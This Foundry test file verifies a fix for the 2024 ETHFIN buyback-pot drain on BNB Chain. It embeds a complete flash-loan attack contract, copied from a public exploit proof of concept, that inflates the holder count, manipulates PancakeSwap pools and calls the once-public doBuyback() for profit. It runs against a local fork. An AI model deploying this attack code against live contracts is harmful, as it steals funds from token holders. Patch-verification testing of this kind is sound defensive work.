// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the ETHFIN (EthernalFinanceII, March 2024) buyback-pot drain.
//
// The fix (patch/fix.diff): doBuyback() goes from `public` to `private`, as its own
// `//set to private` comment says. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/EthernalFinanceII.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-03-ETHFIN_exp --match-path test/ETHFIN_patch.sol -vv

interface IEthernalFinanceII {
    function N_holders() external view returns (uint256);
    function NextBuybackMemberCount() external view returns (uint256);
    function BuybackPotBNB() external view returns (uint256);
    function MainWallet() external view returns (address);
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function doBuyback() external returns (bool);
    function WorkHelper(uint32 shifts) external;
}

interface IPancakeV3FlashPool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

address constant ETHFIN_ADDR = 0x17Bd2E09fA4585c15749F40bb32a6e3dB58522bA;
IEthernalFinanceII constant ETHFIN_TOKEN = IEthernalFinanceII(ETHFIN_ADDR);

/// The DeFiHackLabs attack from test/ETHFIN_exp.sol (testExploit + pancakeV3FlashCallback),
/// moved into its own contract so it can run against both versions.
contract ETHFINAttacker {
    address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    IWBNB constant wbnb = IWBNB(payable(WBNB_ADDR));
    address constant ROUTER_ADDR = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
    Uni_Router_V2 constant router = Uni_Router_V2(payable(ROUTER_ADDR));
    address constant V3_POOL = 0x172fcD41E0913e95784454622d1c3724f546f849;
    address constant EFTOKEN = 0xA964a6dab034A4b5985603f7e86a596c7e0eA96e;
    address constant PANCAKE_SWAP = 0x2b73Ee230dB9d7ddB51B859a3B59Ce48eB5aB4D9; // ethfin-finsimp
    address constant PANCAKE_SWAP2 = 0x168FDb7C2d4249485836595c8576D8f2D7c53a46; // ethfin-ethfin
    address constant PANCAKE_SWAP3 = 0x3544DA62afB297b5cE9DA14845C89b96D376D98C; // ethfin-wbnb

    function run() external {
        uint256 holders = ETHFIN_TOKEN.N_holders();
        uint256 next = ETHFIN_TOKEN.NextBuybackMemberCount();
        uint160 base = 501;
        while (holders <= next) {
            ETHFIN_TOKEN.transfer(address(base), 1);
            holders = ETHFIN_TOKEN.N_holders();
            base++;
        }
        IPancakeV3FlashPool(V3_POOL).flash(
            address(this), 0, 12_000_000_000_000_000_000, abi.encode(0x000000000000000000000000172fcd41e0913e95784454622d1c3724f546f849)
        );
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        wbnb.approve(ROUTER_ADDR, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = WBNB_ADDR;
        path[1] = EFTOKEN;
        router.swapTokensForExactTokens(
            543_357_312_592_081_354_942_659_827, 12_000_000_000_000_000_000, path, PANCAKE_SWAP, block.timestamp + 120
        );
        IPancakePair(PANCAKE_SWAP).skim(EFTOKEN);

        router.swapTokensForExactTokens(10, wbnb.balanceOf(address(this)), path, PANCAKE_SWAP2, block.timestamp + 120);
        path[1] = ETHFIN_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            wbnb.balanceOf(address(this)) - 1000, 0, path, PANCAKE_SWAP2, block.timestamp + 120
        );
        IPancakePair(PANCAKE_SWAP2).skim(address(this));

        bool status = ETHFIN_TOKEN.doBuyback();
        require(status, "Buyback failed");

        path[1] = EFTOKEN;
        router.swapTokensForExactTokens(10, wbnb.balanceOf(address(this)), path, PANCAKE_SWAP2, block.timestamp + 120);
        uint256 ethfinBalance = ETHFIN_TOKEN.balanceOf(address(this));
        ETHFIN_TOKEN.transfer(PANCAKE_SWAP2, ethfinBalance);
        IPancakePair(PANCAKE_SWAP2).skim(PANCAKE_SWAP3);

        address[] memory path2 = new address[](2);
        path2[0] = ETHFIN_ADDR;
        path2[1] = WBNB_ADDR;
        uint256[] memory amountsOut = router.getAmountsOut(ethfinBalance, path2);
        IPancakePair(PANCAKE_SWAP3).swap(0, amountsOut[1], address(this), "");

        wbnb.transfer(V3_POOL, 12_001_200_000_000_000_000);
        wbnb.withdraw(wbnb.balanceOf(address(this)));
    }

    receive() external payable {}
}

contract ETHFINPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x17bd2e09fa4585c15749f40bb32a6e3db58522ba.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_400_485 - 1);
        vm.label(ETHFIN_ADDR, "EthernalFinanceII");
    }

    function _applyPatch() internal {
        vm.etch(ETHFIN_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (ETHFINAttacker attacker) {
        attacker = new ETHFINAttacker();
        deal(ETHFIN_ADDR, address(attacker), 1500); // same seed as the PoC's setUp()
    }

    /// Control: on the original code the attack drains the buyback pot into the attacker.
    function test_vulnerable_buybackPotDrained() public {
        ETHFINAttacker attacker = _newAttacker();
        uint256 potBefore = ETHFIN_TOKEN.BuybackPotBNB();
        attacker.run();
        uint256 potAfter = ETHFIN_TOKEN.BuybackPotBNB();
        emit log_named_decimal_uint("vulnerable: attacker BNB profit", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: BuybackPotBNB before", potBefore, 18);
        emit log_named_decimal_uint("vulnerable: BuybackPotBNB after", potAfter, 18);
        assertGt(address(attacker).balance, 2 ether, "attacker profits > 2 BNB");
        assertEq(potAfter, potBefore - potBefore * 40 / 100, "40% of the pot was spent");
    }

    /// The patched contract: the same attack reverts at the doBuyback() call and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ETHFINAttacker attacker = _newAttacker();
        uint256 potBefore = ETHFIN_TOKEN.BuybackPotBNB();
        uint256 contractBnbBefore = ETHFIN_ADDR.balance;
        uint256 nextBefore = ETHFIN_TOKEN.NextBuybackMemberCount();

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker BNB profit", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: BuybackPotBNB after", ETHFIN_TOKEN.BuybackPotBNB(), 18);
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(ETHFIN_TOKEN.BuybackPotBNB(), potBefore, "buyback pot untouched");
        assertEq(ETHFIN_ADDR.balance, contractBnbBefore, "contract BNB untouched");
        assertEq(ETHFIN_TOKEN.NextBuybackMemberCount(), nextBefore, "no buyback happened");

        // The function itself is gone from the external interface: a direct call reverts too.
        vm.expectRevert(bytes(""));
        ETHFIN_TOKEN.doBuyback();
    }

    /// The buyback still runs through the contract's own scheduler: WorkHelper (admin only)
    /// cycles doWork tasks 0..3; task 3 runs a due airdrop round first, and on the next
    /// cycle calls the now-private doBuyback().
    function test_patched_schedulerStillRunsBuyback() public {
        _applyPatch();
        // Organic holder growth past the threshold (honest 1-unit transfers to new holders).
        address holder = makeAddr("holder");
        deal(ETHFIN_ADDR, holder, 10_000);
        uint256 next = ETHFIN_TOKEN.NextBuybackMemberCount();
        uint160 base = 501;
        vm.startPrank(holder);
        while (ETHFIN_TOKEN.N_holders() < next) {
            ETHFIN_TOKEN.transfer(address(base), 1);
            base++;
        }
        vm.stopPrank();
        assertEq(ETHFIN_TOKEN.balanceOf(address(501)), 1, "plain transfers still work");

        uint256 potBefore = ETHFIN_TOKEN.BuybackPotBNB();
        vm.prank(ETHFIN_TOKEN.MainWallet());
        ETHFIN_TOKEN.WorkHelper(8); // two rounds of tasks 0..3
        emit log_named_decimal_uint("patched: BuybackPotBNB before scheduler", potBefore, 18);
        emit log_named_decimal_uint("patched: BuybackPotBNB after scheduler", ETHFIN_TOKEN.BuybackPotBNB(), 18);
        assertEq(ETHFIN_TOKEN.BuybackPotBNB(), potBefore - potBefore * 40 / 100, "scheduler spent 40% of the pot");
        assertGt(ETHFIN_TOKEN.NextBuybackMemberCount(), next, "buyback ran: threshold advanced");

        // An outsider still cannot trigger it directly.
        vm.prank(makeAddr("outsider"));
        vm.expectRevert(bytes(""));
        ETHFIN_TOKEN.doBuyback();
    }
}
